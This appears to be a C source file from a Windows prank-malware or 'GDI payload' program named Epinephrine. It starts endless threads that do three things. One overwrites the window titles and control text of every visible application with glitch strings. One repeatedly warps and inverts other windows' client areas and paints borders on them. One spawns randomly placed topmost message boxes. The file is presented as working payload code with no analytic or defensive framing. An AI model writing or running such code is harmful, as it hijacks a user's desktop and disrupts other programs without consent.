#include "Epinephrine.h"

static LRESULT CALLBACK CbtRandomPosHook( int code, WPARAM wparam, LPARAM lparam )
{
	if( code == HCBT_ACTIVATE )
	{
		HWND hwnd = ( HWND ) wparam;
		RECT rect;

		if( GetWindowRect( hwnd, &rect ) )
		{
			int box_w = rect.right - rect.left;
			int box_h = rect.bottom - rect.top;
			int max_x = ( Width > box_w ) ? ( Width - box_w ) : 1;
			int max_y = ( Height > box_h ) ? ( Height - box_h ) : 1;

			int pos_x = X + ( int ) ( Xorshift32( ) % ( uint32_t ) max_x );
			int pos_y = Y + ( int ) ( Xorshift32( ) % ( uint32_t ) max_y );

			SetWindowPos( hwnd, HWND_TOPMOST, pos_x, pos_y, 0, 0, SWP_NOSIZE | SWP_NOACTIVATE );
		}
	}

	return CallNextHookEx( NULL, code, wparam, lparam );
}

static DWORD WINAPI SingleMsgBoxProc( LPVOID param )
{
	static LPCWSTR MESSAGES[ 4 ] = {
		L"ADRENALINE OVERFLOW",
		L"SYNAPSE DESYNC DETECTED",
		L"0xDEADFEED // SYSTEM PULSE",
		L"CRITICAL OVERCLOCK"
	};

	const UINT ICON_TYPES[ 4 ] = {
		MB_ICONERROR,
		MB_ICONWARNING,
		MB_ICONINFORMATION,
		MB_ICONSTOP
	};

	uint32_t idx = ( uint32_t ) ( uintptr_t ) param;
	HHOOK    hook = SetWindowsHookExW( WH_CBT, CbtRandomPosHook, NULL, GetCurrentThreadId( ) );

	MessageBoxW( NULL, MESSAGES[ idx & 3 ], L"EPINEPHRINE", MB_OK | ICON_TYPES[ idx & 3 ] );

	if( hook != NULL )
	{
		UnhookWindowsHookEx( hook );
	}
	return 0;
}

static void CorruptWindowText( HWND hwnd )
{
	static LPCWSTR GLITCH_STRINGS[ 6 ] = {
		L"EPINEPHRINE",
		L"0xDEADFEED",
		L"SYNAPSE OVERLOAD",
		L"ADRENALINE // 0xFF",
		L"SYSTEM PULSE",
		L"CRITICAL OVERCLOCK"
	};

	const UINT TIMEOUT_MS = 10;

	LPCWSTR   text = GLITCH_STRINGS[ Xorshift32( ) % 6 ];
	DWORD_PTR result = 0;

	SendMessageTimeoutW(
		hwnd,
		WM_SETTEXT,
		0,
		( LPARAM ) text,
		SMTO_ABORTIFHUNG | SMTO_NOTIMEOUTIFNOTHUNG,
		TIMEOUT_MS,
		&result
	);
}

static BOOL CALLBACK CorruptChildTextProc( HWND hwnd, LPARAM lparam )
{
	( void ) lparam;

	if( IsWindowVisible( hwnd ) && ( GetWindowTextLengthW( hwnd ) > 0 ) )
	{
		CorruptWindowText( hwnd );
	}

	return TRUE;
}

static BOOL CALLBACK CorruptTopWindowProc( HWND hwnd, LPARAM lparam )
{
	typedef HRESULT( WINAPI *DWM_GET_WINDOW_ATTR_FN )( HWND, DWORD, PVOID, DWORD );

	const DWORD DWMWA_CLOAKED_ATTR = 14;

	static DWM_GET_WINDOW_ATTR_FN s_dwm_get_attr = NULL;
	static BOOL                   s_dwm_checked = FALSE;

	LONG  style;
	LONG  ex_style;
	DWORD cloaked = 0;

	( void ) lparam;

	if( !IsWindowVisible( hwnd ) || IsIconic( hwnd ) )
	{
		return TRUE;
	}

	style = GetWindowLongW( hwnd, GWL_STYLE );
	ex_style = GetWindowLongW( hwnd, GWL_EXSTYLE );

	if( ( ( style & WS_CAPTION ) == 0 ) && ( ( style & WS_THICKFRAME ) == 0 ) )
	{
		return TRUE;
	}

	if( ( ex_style & WS_EX_TOOLWINDOW ) || ( ex_style & WS_EX_NOACTIVATE ) )
	{
		return TRUE;
	}

	if( !s_dwm_checked )
	{
		HMODULE dwmapi = LoadLibraryW( L"dwmapi.dll" );
		if( dwmapi != NULL )
		{
			s_dwm_get_attr = ( DWM_GET_WINDOW_ATTR_FN ) GetProcAddress( dwmapi, "DwmGetWindowAttribute" );
		}
		s_dwm_checked = TRUE;
	}

	if( s_dwm_get_attr != NULL )
	{
		if( SUCCEEDED( s_dwm_get_attr( hwnd, DWMWA_CLOAKED_ATTR, &cloaked, sizeof( cloaked ) ) ) && ( cloaked != 0 ) )
		{
			return TRUE;
		}
	}

	if( GetWindowTextLengthW( hwnd ) > 0 )
	{
		CorruptWindowText( hwnd );
	}

	EnumChildWindows( hwnd, CorruptChildTextProc, 0 );

	return TRUE;
}

static BOOL CALLBACK WarpWindowClientProc( HWND hwnd, LPARAM lparam )
{
	typedef HRESULT( WINAPI *DWM_GET_WINDOW_ATTR_FN )( HWND, DWORD, PVOID, DWORD );

	const DWORD DWMWA_CLOAKED_ATTR = 14;
	const int   MIN_CLIENT_SIZE = 80;
	const int   BORDER_THICKNESS = 4;

	static DWM_GET_WINDOW_ATTR_FN s_dwm_get_attr = NULL;
	static BOOL                   s_dwm_checked = FALSE;

	static const COLORREF BORDER_COLORS[ 4 ] = {
		RGB( 255, 0, 128 ),
		RGB( 0, 255, 255 ),
		RGB( 255, 230, 0 ),
		RGB( 0, 255, 100 )
	};

	LONG  style;
	LONG  ex_style;
	DWORD cloaked = 0;
	RECT  client;
	HDC   win_dc;
	int   cw;
	int   ch;

	( void ) lparam;

	if( !IsWindowVisible( hwnd ) || IsIconic( hwnd ) )
	{
		return TRUE;
	}

	style = GetWindowLongW( hwnd, GWL_STYLE );
	ex_style = GetWindowLongW( hwnd, GWL_EXSTYLE );

	if( ( ( style & WS_CAPTION ) == 0 ) && ( ( style & WS_THICKFRAME ) == 0 ) )
	{
		return TRUE;
	}

	if( ( ex_style & WS_EX_TOOLWINDOW ) || ( ex_style & WS_EX_NOACTIVATE ) )
	{
		return TRUE;
	}

	if( GetWindowTextLengthW( hwnd ) == 0 )
	{
		return TRUE;
	}

	if( !s_dwm_checked )
	{
		HMODULE dwmapi = LoadLibraryW( L"dwmapi.dll" );
		if( dwmapi != NULL )
		{
			s_dwm_get_attr = ( DWM_GET_WINDOW_ATTR_FN ) GetProcAddress( dwmapi, "DwmGetWindowAttribute" );
		}
		s_dwm_checked = TRUE;
	}

	if( s_dwm_get_attr != NULL )
	{
		if( SUCCEEDED( s_dwm_get_attr( hwnd, DWMWA_CLOAKED_ATTR, &cloaked, sizeof( cloaked ) ) ) && ( cloaked != 0 ) )
		{
			return TRUE;
		}
	}

	if( !GetClientRect( hwnd, &client ) )
	{
		return TRUE;
	}

	cw = client.right - client.left;
	ch = client.bottom - client.top;
	if( ( cw < MIN_CLIENT_SIZE ) || ( ch < MIN_CLIENT_SIZE ) )
	{
		return TRUE;
	}

	win_dc = GetDC( hwnd );
	if( win_dc == NULL )
	{
		return TRUE;
	}

	switch( Xorshift32( ) & 3 )
	{
		case 0:
		{
			int   inset_x = 10 + ( int ) ( Xorshift32( ) & 15 );
			int   inset_y = ( inset_x * ch ) / cw;
			DWORD rop = ( Xorshift32( ) & 1 ) ? SRCINVERT : SRCCOPY;

			StretchBlt(
				win_dc,
				inset_x,
				inset_y,
				cw - ( inset_x * 2 ),
				ch - ( inset_y * 2 ),
				win_dc,
				0,
				0,
				cw,
				ch,
				rop
			);
			break;
		}

		case 1:
		{
			POINT pts[ 3 ];
			int   dir = ( Xorshift32( ) & 1 ) ? 1 : -1;
			int   twist = dir * ( 12 + ( int ) ( Xorshift32( ) & 15 ) );

			pts[ 0 ].x = twist;
			pts[ 0 ].y = 0;
			pts[ 1 ].x = cw + twist;
			pts[ 1 ].y = twist;
			pts[ 2 ].x = -twist;
			pts[ 2 ].y = ch - twist;

			PlgBlt( win_dc, pts, win_dc, 0, 0, cw, ch, NULL, 0, 0 );
			break;
		}

		case 2:
		{
			int iter;
			for( iter = 0; iter < 6; iter++ )
			{
				int slice_w = ( int ) ( Xorshift32( ) % 24 ) + 6;
				int src_x = ( cw > slice_w ) ? ( int ) ( Xorshift32( ) % ( uint32_t ) ( cw - slice_w ) ) : 0;
				int drop_y = ( int ) ( Xorshift32( ) % 16 ) + 4;

				if( ch > drop_y )
				{
					BitBlt(
						win_dc,
						src_x,
						drop_y,
						slice_w,
						ch - drop_y,
						win_dc,
						src_x,
						0,
						SRCCOPY
					);
				}
			}
			break;
		}

		default:
		{
			int   bw = ( cw / 3 ) + 16;
			int   bh = ( ch / 3 ) + 16;
			int   sx = ( cw > bw ) ? ( int ) ( Xorshift32( ) % ( uint32_t ) ( cw - bw ) ) : 0;
			int   sy = ( ch > bh ) ? ( int ) ( Xorshift32( ) % ( uint32_t ) ( ch - bh ) ) : 0;
			int   dx = ( cw > bw ) ? ( int ) ( Xorshift32( ) % ( uint32_t ) ( cw - bw ) ) : 0;
			int   dy = ( ch > bh ) ? ( int ) ( Xorshift32( ) % ( uint32_t ) ( ch - bh ) ) : 0;
			DWORD rop = ( Xorshift32( ) & 1 ) ? DSTINVERT : SRCINVERT;

			BitBlt( win_dc, dx, dy, bw, bh, win_dc, sx, sy, rop );
			break;
		}
	}

	HBRUSH border_brush = CreateSolidBrush( BORDER_COLORS[ Xorshift32( ) & 3 ] );
	if( border_brush != NULL )
	{
		RECT edge;

		edge.left = 0; edge.top = 0; edge.right = cw; edge.bottom = BORDER_THICKNESS;
		FillRect( win_dc, &edge, border_brush );

		edge.top = ch - BORDER_THICKNESS; edge.bottom = ch;
		FillRect( win_dc, &edge, border_brush );

		edge.left = 0; edge.top = 0; edge.right = BORDER_THICKNESS; edge.bottom = ch;
		FillRect( win_dc, &edge, border_brush );

		edge.left = cw - BORDER_THICKNESS; edge.right = cw;
		FillRect( win_dc, &edge, border_brush );

		DeleteObject( border_brush );
	}

	ReleaseDC( hwnd, win_dc );

	return TRUE;
}

static DWORD WINAPI TextSubPayloadThread( LPVOID param )
{
	const DWORD CORRUPT_INTERVAL_MS = 120;

	( void ) param;

	while( TRUE )
	{
		EnumWindows( CorruptTopWindowProc, 0 );
		Sleep( CORRUPT_INTERVAL_MS );
	}

	return 0;
}

static DWORD WINAPI ClientWarpSubPayloadThread( LPVOID param )
{
	const DWORD WARP_INTERVAL_MS = 45;

	( void ) param;

	while( TRUE )
	{
		EnumWindows( WarpWindowClientProc, 0 );
		Sleep( WARP_INTERVAL_MS );
	}

	return 0;
}

static DWORD WINAPI MsgBoxSubPayloadThread( LPVOID param )
{
	const DWORD SPAWN_INTERVAL_MS = 150;
	const int   MAX_BOX_COUNT = 5;

	int count;

	( void ) param;

	for( count = 0; count < MAX_BOX_COUNT; count++ )
	{
		HANDLE th = CreateThread( NULL, 0, SingleMsgBoxProc, ( LPVOID ) ( uintptr_t ) count, 0, NULL );
		if( th != NULL )
		{
			CloseHandle( th );
		}
		Sleep( SPAWN_INTERVAL_MS );
	}

	return 0;
}

void StartSubPayloads( void )
{
	HANDLE text_thread = CreateThread( NULL, 0, TextSubPayloadThread, NULL, 0, NULL );
	HANDLE warp_thread = CreateThread( NULL, 0, ClientWarpSubPayloadThread, NULL, 0, NULL );
	HANDLE msgbox_thread = CreateThread( NULL, 0, MsgBoxSubPayloadThread, NULL, 0, NULL );

	if( text_thread != NULL )
	{
		CloseHandle( text_thread );
	}

	if( warp_thread != NULL )
	{
		CloseHandle( warp_thread );
	}

	if( msgbox_thread != NULL )
	{
		CloseHandle( msgbox_thread );
	}
}
